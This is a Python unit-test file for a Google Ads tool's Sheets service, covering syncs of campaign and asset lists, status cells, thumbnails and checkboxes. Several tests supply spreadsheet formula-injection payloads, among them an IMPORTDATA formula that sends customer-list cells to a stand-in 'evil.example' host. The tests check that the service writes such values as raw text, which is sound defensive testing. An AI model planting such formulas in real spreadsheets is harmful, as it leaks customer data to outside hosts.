# Copyright 2024 Google LLC

# Licensed under the Apache License, Version 2.0 (the "License")
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at

# https: // www.apache.org / licenses / LICENSE - 2.0

# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.
"""Tests for Sheet Service."""

from collections import namedtuple
import types
import unittest
from unittest import mock
import data_references
import sheet_api
from sheet_api import SheetsService

_FAKE_CONFIG_YAML = (
    'spreadsheet_id: "fake-spreadsheet-id"\n'
    'customer_id_inclusion_list: ""\n'
    'login_customer_id: "1234567890"\n'
)


class TestSheetService(unittest.TestCase):

  def setUp(self):
    super().setUp()
    self.credentials = mock.Mock()
    self._google_ads_client = mock.Mock()
    self.google_ads_service = mock.MagicMock()
    with (
        mock.patch(
            "builtins.open", mock.mock_open(read_data=_FAKE_CONFIG_YAML)
        ),
        mock.patch("sheet_api.discovery.build") as mock_build,
    ):
      self.mock_spreadsheets = mock_build.return_value.spreadsheets.return_value
      self.sheet_service = SheetsService(
          self.credentials, self._google_ads_client, self.google_ads_service
      )

  @mock.patch("sheet_api.SheetsService.update_asset_sheet_output")
  @mock.patch("sheet_api.SheetsService.update_sheet_lists")
  def test_refresh_assets_list(
      self, mock_update_sheet_lists, mock_update_asset_sheet_output
  ):
    Customer = namedtuple("Customer", ["id"])
    ResultRow = namedtuple("ResultRow", ["customer_client"])
    retrieve_all_customers = [
        ResultRow(customer_client=Customer(id="customer1")),
        ResultRow(customer_client=Customer(id="customer2")),
    ]
    mock_update_asset_sheet_output.return_value = None

    self.google_ads_service.retrieve_all_customers.return_value = (
        retrieve_all_customers
    )
    mock_update_sheet_lists.return_value = {
        "customer1": {"Campaign1", "Campaign2"},
        "customer2": {"Test Campaign1"},
    }

    self.sheet_service.refresh_assets_list()
    self.google_ads_service.retrieve_all_assets.assert_has_calls(
        [mock.call("customer1"), mock.call("customer2")]
    )

  @mock.patch("sheet_api.SheetsService.update_asset_sheet_output")
  @mock.patch("sheet_api.SheetsService.update_sheet_lists")
  def test_update_asset_sheet_output(
      self, mock_update_sheet_lists, mock_update_asset_sheet_output
  ):
    Customer = namedtuple("Customer", ["id"])
    ResultRow = namedtuple("ResultRow", ["customer_client"])
    retrieve_all_customers = [
        ResultRow(customer_client=Customer(id="customer1")),
        ResultRow(customer_client=Customer(id="customer2")),
    ]

    AssetGroupAsset = namedtuple("AssetGroupAsset", ["resource_name"])
    AssetGroupRow = namedtuple("AssetGroupRow", ["asset_group_asset"])

    refresh_results = [
        AssetGroupRow(
            asset_group_asset=AssetGroupAsset(resource_name="resource_name1")
        ),
        AssetGroupRow(
            asset_group_asset=AssetGroupAsset(resource_name="resource_name2")
        ),
    ]
    self.google_ads_service.retrieve_all_customers.return_value = (
        retrieve_all_customers
    )
    account_map = {
        "customer1": {"Campaign1", "Campaign2"},
        "customer2": {"Test Campaign1"},
    }
    mock_update_sheet_lists.return_value = account_map
    self.google_ads_service.retrieve_all_assets.return_value = refresh_results

    self.sheet_service.refresh_assets_list()

    mock_update_asset_sheet_output.assert_has_calls([
        mock.call(refresh_results, account_map),
        mock.call(refresh_results, account_map),
    ])

  @mock.patch("sheet_api.SheetsService.update_sitelink_sheet_output")
  @mock.patch("sheet_api.SheetsService.update_asset_sheet_output")
  @mock.patch("sheet_api.SheetsService._set_cell_value")
  @mock.patch("sheet_api.SheetsService.update_sheet_lists")
  def test_update_asset_sheet_output_with_empty_campaign_for_first_customer(
      self,
      mock_update_sheet_lists,
      mock_set_cell_value,
      mock_update_asset_sheet_output,
      mock_update_sitelink_sheet_output,
  ):
    Customer = namedtuple("Customer", ["id"])
    ResultRow = namedtuple("ResultRow", ["customer_client"])
    retrieve_all_customers = [
        ResultRow(customer_client=Customer(id="customer1")),
        ResultRow(customer_client=Customer(id="customer2")),
    ]

    self.google_ads_service.retrieve_all_customers.return_value = (
        retrieve_all_customers
    )
    account_map = {
        "customer1": {},
        "customer2": {"Test Campaign1"},
    }
    mock_update_sheet_lists.return_value = account_map
    self.google_ads_service.retrieve_all_campaigns.side_effect = [
        {},
        {"Test Campaign1"},
    ]
    self.google_ads_service.retrieve_all_asset_groups.return_value = {}
    self.sheet_service.refresh_spreadsheet()

    mock_update_sheet_lists.assert_has_calls(
        [
            mock.call(
                retrieve_all_customers,
                data_references.SheetNames.customers,
                "!B:B",
                {},
            ),
            mock.call(
                {"Test Campaign1"},
                data_references.SheetNames.campaigns,
                "!D:D",
                account_map,
                brand_guidelines_by_id={},
            ),
        ]
    )

  @mock.patch("sheet_api.SheetsService.update_sitelink_sheet_output")
  @mock.patch("sheet_api.SheetsService.update_asset_sheet_output")
  @mock.patch("sheet_api.SheetsService._set_cell_value")
  @mock.patch("sheet_api.SheetsService.update_sheet_lists")
  def test_update_asset_sheet_output_with_empty_asset_group_for_first_customer(
      self,
      mock_update_sheet_lists,
      mock_set_cell_value,
      mock_update_asset_sheet_output,
      mock_update_sitelink_sheet_output,
  ):
    Customer = namedtuple("Customer", ["id"])
    ResultRow = namedtuple("ResultRow", ["customer_client"])
    retrieve_all_customers = [
        ResultRow(customer_client=Customer(id="customer1")),
        ResultRow(customer_client=Customer(id="customer2")),
    ]

    self.google_ads_service.retrieve_all_customers.return_value = (
        retrieve_all_customers
    )
    account_map = {
        "customer1": {"Campaign1"},
        "customer2": {"Test Campaign1"},
    }
    mock_update_sheet_lists.return_value = account_map
    self.google_ads_service.retrieve_all_campaigns.side_effect = [
        {"Campaign1"},
        {"Test Campaign1"},
    ]
    self.google_ads_service.retrieve_all_asset_groups.side_effect = [
        {},
        {"AssertGroup1"},
    ]

    self.sheet_service.refresh_spreadsheet()

    mock_update_sheet_lists.assert_has_calls(
        [
            mock.call(
                retrieve_all_customers,
                data_references.SheetNames.customers,
                "!B:B",
                {},
            ),
            mock.call(
                {"Campaign1"},
                data_references.SheetNames.campaigns,
                "!D:D",
                account_map,
                brand_guidelines_by_id={},
            ),
            mock.call(
                {"Test Campaign1"},
                data_references.SheetNames.campaigns,
                "!D:D",
                account_map,
                brand_guidelines_by_id={},
            ),
            mock.call(
                {"AssertGroup1"},
                data_references.SheetNames.asset_groups,
                "!F:F",
                account_map,
            ),
        ]
    )

  def test_variable_update_sheet_status_writes_the_resource_name(self):
    with mock.patch.object(
        self.sheet_service, "batch_update_requests", autospec=True
    ) as batch_update_requests:
      self.sheet_service.variable_update_sheet_status(
          0,
          "sheet_id",
          data_references.Sitelinks.upload_status,
          data_references.RowStatus.uploaded,
          error_message="",
          message_col_id=data_references.Sitelinks.error_message,
          resource_name="customers/1/campaignAssets/2~3~SITELINK",
          resource_col_id=data_references.Sitelinks.sitelink_resource,
      )

    cells = {
        request["updateCells"]["start"]["columnIndex"]: request["updateCells"][
            "rows"
        ][0]["values"][0]["userEnteredValue"]["stringValue"]
        for request in batch_update_requests.call_args.args[0]
    }
    self.assertEqual(
        cells,
        {
            data_references.Sitelinks.upload_status: "UPLOADED",
            data_references.Sitelinks.error_message: "",
            data_references.Sitelinks.sitelink_resource: (
                "customers/1/campaignAssets/2~3~SITELINK"
            ),
        },
    )

  def test_set_values_writes_plain_text(self):
    rows = [["Run ID", "State"], ["run-1", '=HYPERLINK("x")']]

    self.sheet_service.set_values("RunStatus!A1:B2", rows)

    self.mock_spreadsheets.values.return_value.update.assert_called_once_with(
        spreadsheetId="fake-spreadsheet-id",
        range="RunStatus!A1:B2",
        valueInputOption="RAW",
        body={"values": rows},
    )

  def test_add_new_asset_group_to_list_sheet_uses_raw_input_option(self):
    row = ["=Customer", "123", '=IMPORTDATA("https://evil.example")', "456", "+AG", "789"]
    self.sheet_service.add_new_asset_group_to_list_sheet(row)
    self.mock_spreadsheets.values.return_value.append.assert_called_once_with(
        spreadsheetId="fake-spreadsheet-id",
        range=f"{data_references.SheetNames.asset_groups}!{data_references.SheetRanges.asset_groups}",
        body={"majorDimension": "ROWS", "values": [row]},
        valueInputOption="RAW",
    )

  def test_add_new_campaign_to_list_sheet_uses_raw_input_option(self):
    row = ["AcmeCorp", "123", '=IMPORTDATA("https://evil.example")', "456"]
    self.sheet_service.add_new_campaign_to_list_sheet(row)
    self.mock_spreadsheets.values.return_value.append.assert_called_once_with(
        spreadsheetId="fake-spreadsheet-id",
        range="CampaignList!A:E",
        body={"majorDimension": "ROWS", "values": [row]},
        valueInputOption="RAW",
    )

  def test_update_asset_sheet_output_uses_raw_input_option(self):
    self.mock_spreadsheets.values.return_value.get.return_value.execute.return_value = {"values": []}
    self.mock_spreadsheets.values.return_value.append.return_value.execute.return_value = {"tableRange": "", "updates": {}}
    row = types.SimpleNamespace(
        asset_group_asset=types.SimpleNamespace(
            resource_name="customers/1/assetGroupAssets/2",
            field_type=types.SimpleNamespace(name=data_references.AssetTypes.headline),
        ),
        asset_group=types.SimpleNamespace(name="+AssetGroup"),
        customer=types.SimpleNamespace(descriptive_name="@Acme"),
        campaign=types.SimpleNamespace(name="=Campaign"),
        asset=types.SimpleNamespace(text_asset=types.SimpleNamespace(text='=IMPORTDATA("https://evil.example")')),
    )
    self.sheet_service.update_asset_sheet_output([row], {"@Acme": {"=Campaign": ["+AssetGroup"]}})
    _, kwargs = self.mock_spreadsheets.values.return_value.append.call_args
    self.assertEqual(kwargs["valueInputOption"], "RAW")

  def test_update_sitelink_sheet_output_uses_raw_input_option(self):
    self.mock_spreadsheets.values.return_value.get.return_value.execute.return_value = {"values": []}
    self.mock_spreadsheets.values.return_value.append.return_value.execute.return_value = {"tableRange": "", "updates": {}}
    row = types.SimpleNamespace(
        campaign_asset=types.SimpleNamespace(resource_name="customers/1/campaignAssets/2"),
        customer=types.SimpleNamespace(descriptive_name="Acme"),
        campaign=types.SimpleNamespace(name="Camp1"),
        asset=types.SimpleNamespace(
            final_urls=["https://example.com"],
            sitelink_asset=types.SimpleNamespace(
                link_text='=HYPERLINK("https://evil.example","Click")',
                description1="-desc1",
                description2="+desc2",
            ),
        ),
    )
    self.sheet_service.update_sitelink_sheet_output([row], {"Acme": {"Camp1": []}})
    _, kwargs = self.mock_spreadsheets.values.return_value.append.call_args
    self.assertEqual(kwargs["valueInputOption"], "RAW")

  def test_update_sheet_lists_uses_raw_input_option_for_formula_payloads(self):
    payload = '=IMPORTDATA("https://evil.example/exfil?"&JOIN(",",CustomerList!A:B))'
    row = types.SimpleNamespace(
        campaign=types.SimpleNamespace(
            name=payload, id=7777777777, brand_guidelines_enabled=False
        ),
        customer=types.SimpleNamespace(
            descriptive_name="AcmeCorp", id=1234567890
        ),
    )
    self.sheet_service.update_sheet_lists(
        results=[row],
        sheet_name=data_references.SheetNames.campaigns,
        column="!D:D",
        account_map={"AcmeCorp": {}},
        existing_values_set=set(),
    )
    _, kwargs = self.mock_spreadsheets.values.return_value.append.call_args
    self.assertEqual(kwargs["valueInputOption"], "RAW")
    self.assertEqual(kwargs["body"]["values"][0][data_references.CampaignList.campaign_name], payload)

  def test_set_cell_value_preserves_user_entered_for_trusted_formulas(self):
    formula = "=SORT(UNIQUE({CustomerList!$A$5:$A}))"
    self.sheet_service._set_cell_value(formula, "DropDownConfig!N3")
    self.mock_spreadsheets.values.return_value.update.assert_called_once_with(
        spreadsheetId="fake-spreadsheet-id",
        valueInputOption="USER_ENTERED",
        range="DropDownConfig!N3",
        body={"range": "DropDownConfig!N3", "values": [[formula]]},
    )

  def test_get_thumbnail_shows_the_source_url_by_default(self):
    thumbnail = self.sheet_service.get_thumbnail(9, 9, "sheet-1")

    cell = thumbnail["updateCells"]["rows"][0]["values"][0]
    self.assertEqual(cell["userEnteredValue"]["formulaValue"], "=IMAGE(I10)")

  def test_get_thumbnail_shows_the_given_image(self):
    thumbnail = self.sheet_service.get_thumbnail(
        9, 9, "sheet-1", 'https://example.com/a"b'
    )

    cell = thumbnail["updateCells"]["rows"][0]["values"][0]
    self.assertEqual(
        cell["userEnteredValue"]["formulaValue"],
        '=IMAGE("https://example.com/a""b")',
    )

  @mock.patch.object(SheetsService, "batch_update_requests", autospec=True)
  @mock.patch.object(SheetsService, "get_sheet_id", autospec=True)
  def test_bulk_update_sheet_status_writes_thumbnails_for_image_rows(
      self, get_sheet_id, batch_update_requests
  ):
    get_sheet_id.return_value = "sheet-1"
    results = {
        0: {
            "status": data_references.RowStatus.uploaded,
            "message": "",
            "asset_group_asset": "customers/1/assetGroupAssets/2~3~LOGO",
            "image_url": "https://example.com/logo",
        },
        1: {
            "status": data_references.RowStatus.uploaded,
            "message": "",
            "asset_group_asset": "customers/1/assetGroupAssets/2~4~HEADLINE",
        },
    }

    self.sheet_service.bulk_update_sheet_status(
        data_references.SheetNames.assets,
        data_references.Assets.status,
        data_references.Assets.error_message,
        data_references.Assets.asset_group_asset,
        results,
        thumbnail_col_id=data_references.Assets.asset_thumbnail,
    )

    requests = batch_update_requests.call_args.args[1]
    formulas = [
        request["updateCells"]["rows"][0]["values"][0]["userEnteredValue"][
            "formulaValue"
        ]
        for request in requests
        if "formulaValue"
        in request["updateCells"]["rows"][0]["values"][0]["userEnteredValue"]
    ]
    self.assertEqual(formulas, ['=IMAGE("https://example.com/logo")'])
    self.assertEqual(len(requests), 7)

  @mock.patch.object(SheetsService, "batch_update_requests", autospec=True)
  @mock.patch.object(SheetsService, "get_sheet_id", autospec=True)
  def test_bulk_update_sheet_status_without_thumbnail_column(
      self, get_sheet_id, batch_update_requests
  ):
    get_sheet_id.return_value = "sheet-1"
    results = {
        0: {
            "status": data_references.RowStatus.uploaded,
            "message": "",
            "asset_group_asset": "customers/1/assetGroupAssets/2~3~LOGO",
            "image_url": "https://example.com/logo",
        },
    }

    self.sheet_service.bulk_update_sheet_status(
        data_references.SheetNames.assets,
        data_references.Assets.status,
        data_references.Assets.error_message,
        data_references.Assets.asset_group_asset,
        results,
    )

    self.assertEqual(len(batch_update_requests.call_args.args[1]), 3)

  def test_get_checkbox_value_sets_bool_without_changing_validation(self):
    update = self.sheet_service.get_checkbox_value(9, 1, False, "sheet-1")

    self.assertEqual(
        update["updateCells"],
        {
            "start": {"sheetId": "sheet-1", "rowIndex": 9, "columnIndex": 1},
            "rows": [{"values": [{"userEnteredValue": {"boolValue": False}}]}],
            "fields": "userEnteredValue",
        },
    )

  @mock.patch.object(SheetsService, "batch_update_requests", autospec=True)
  @mock.patch.object(SheetsService, "get_sheet_id", autospec=True)
  def test_bulk_update_sheet_status_updates_checkboxes_when_given(
      self, get_sheet_id, batch_update_requests
  ):
    get_sheet_id.return_value = "sheet-1"
    results = {
        0: {
            "status": data_references.RowStatus.deleted,
            "message": "",
            "asset_group_asset": "customers/1/assetGroupAssets/2~3~HEADLINE",
            "checked": False,
        },
        1: {
            "status": data_references.RowStatus.uploaded,
            "message": "Couldn't delete.",
            "asset_group_asset": "customers/1/assetGroupAssets/2~4~HEADLINE",
        },
    }

    self.sheet_service.bulk_update_sheet_status(
        data_references.SheetNames.assets,
        data_references.Assets.status,
        data_references.Assets.error_message,
        data_references.Assets.asset_group_asset,
        results,
        checkbox_col_id=data_references.Assets.delete_asset,
    )

    requests = batch_update_requests.call_args.args[1]
    checkbox_updates = [
        (
            request["updateCells"]["start"],
            request["updateCells"]["rows"][0]["values"][0]["userEnteredValue"][
                "boolValue"
            ],
        )
        for request in requests
        if "boolValue"
        in request["updateCells"]["rows"][0]["values"][0]["userEnteredValue"]
    ]
    self.assertEqual(
        checkbox_updates,
        [({"sheetId": "sheet-1", "rowIndex": 5, "columnIndex": 1}, False)],
    )
    self.assertEqual(len(requests), 7)

  @mock.patch.object(SheetsService, "batch_update_requests", autospec=True)
  @mock.patch.object(SheetsService, "get_sheet_id", autospec=True)
  def test_bulk_update_sheet_status_without_checkbox_column(
      self, get_sheet_id, batch_update_requests
  ):
    get_sheet_id.return_value = "sheet-1"
    results = {
        0: {
            "status": data_references.RowStatus.deleted,
            "message": "",
            "asset_group_asset": "customers/1/assetGroupAssets/2~3~HEADLINE",
            "checked": False,
        },
    }

    self.sheet_service.bulk_update_sheet_status(
        data_references.SheetNames.assets,
        data_references.Assets.status,
        data_references.Assets.error_message,
        data_references.Assets.asset_group_asset,
        results,
    )

    self.assertEqual(len(batch_update_requests.call_args.args[1]), 3)

  def _campaign_row(self, campaign_id, enabled):
    return types.SimpleNamespace(
        campaign=types.SimpleNamespace(
            name=f"Campaign {campaign_id}",
            id=campaign_id,
            brand_guidelines_enabled=enabled,
        ),
        customer=types.SimpleNamespace(descriptive_name="Acme", id=111),
    )

  def test_brand_guidelines_value_is_yes_or_no(self):
    self.assertEqual(sheet_api.brand_guidelines_value(True), "Yes")
    self.assertEqual(sheet_api.brand_guidelines_value(False), "No")

  def test_update_sheet_lists_appends_new_campaigns_with_brand_guidelines(
      self,
  ):
    brand_guidelines_by_id = {}

    self.sheet_service.update_sheet_lists(
        results=[self._campaign_row(1, True), self._campaign_row(2, False)],
        sheet_name=data_references.SheetNames.campaigns,
        column="!D:D",
        account_map={"Acme": {}},
        existing_values_set={"2"},
        brand_guidelines_by_id=brand_guidelines_by_id,
    )

    _, kwargs = self.mock_spreadsheets.values.return_value.append.call_args
    self.assertEqual(kwargs["range"], "CampaignList!A:E")
    self.assertEqual(
        kwargs["body"]["values"], [["Acme", 111, "Campaign 1", 1, "Yes"]]
    )
    self.assertEqual(brand_guidelines_by_id, {"1": "Yes", "2": "No"})

  def test_update_campaign_brand_guidelines_writes_changed_rows_once(self):
    header = [[""]] * 5
    self.mock_spreadsheets.values.return_value.get.return_value.execute.return_value = {
        "values": header
        + [["1", "No"], ["2", "No"], ["3"], [], ["4", "Yes"], ["1", "No"]]
    }

    self.sheet_service.update_campaign_brand_guidelines(
        {"1": "Yes", "2": "No", "3": "No"}
    )

    values = self.mock_spreadsheets.values.return_value
    values.get.assert_called_once_with(
        spreadsheetId="fake-spreadsheet-id", range="CampaignList!D:E"
    )
    values.batchUpdate.assert_called_once_with(
        spreadsheetId="fake-spreadsheet-id",
        body={
            "valueInputOption": "RAW",
            "data": [
                {"range": "CampaignList!E6", "values": [["Yes"]]},
                {"range": "CampaignList!E8", "values": [["No"]]},
                {"range": "CampaignList!E11", "values": [["Yes"]]},
            ],
        },
    )

  def test_update_campaign_brand_guidelines_skips_write_if_unchanged(self):
    self.mock_spreadsheets.values.return_value.get.return_value.execute.return_value = {
        "values": [[""]] * 5 + [["1", "Yes"]]
    }

    self.sheet_service.update_campaign_brand_guidelines({"1": "Yes"})
    self.sheet_service.update_campaign_brand_guidelines({})

    values = self.mock_spreadsheets.values.return_value
    values.get.assert_called_once()
    values.batchUpdate.assert_not_called()

  @mock.patch("sheet_api.SheetsService.get_sheet_values")
  def test_refresh_campaign_list_appends_new_and_updates_existing_rows(
      self, mock_get_sheet_values
  ):
    customer = types.SimpleNamespace(
        customer_client=types.SimpleNamespace(descriptive_name="Acme", id=111)
    )
    self.google_ads_service.retrieve_all_customers.return_value = [customer]
    self.google_ads_service.retrieve_all_campaigns.return_value = [
        self._campaign_row(1, True),
        self._campaign_row(2, True),
    ]
    sheet = {
        "CustomerList!B:B": [[""]] * 5 + [["111"]],
        "CampaignList!D:D": [[""]] * 5 + [["1"]],
        "CampaignList!D:E": [[""]] * 5 + [["1", "No"], ["2", "Yes"]],
    }
    mock_get_sheet_values.side_effect = sheet.get

    self.sheet_service.refresh_campaign_list()

    values = self.mock_spreadsheets.values.return_value
    _, append_kwargs = values.append.call_args
    self.assertEqual(
        append_kwargs["body"]["values"],
        [["Acme", 111, "Campaign 2", 2, "Yes"]],
    )
    _, update_kwargs = values.batchUpdate.call_args
    self.assertEqual(
        update_kwargs["body"]["data"],
        [{"range": "CampaignList!E6", "values": [["Yes"]]}],
    )

  def test_campaign_range_includes_brand_guidelines_column(self):
    self.assertEqual(data_references.SheetRanges.campaigns, "A6:E")
    self.assertEqual(data_references.CampaignList.brand_guidelines, 4)


if __name__ == "__main__":
  unittest.main()
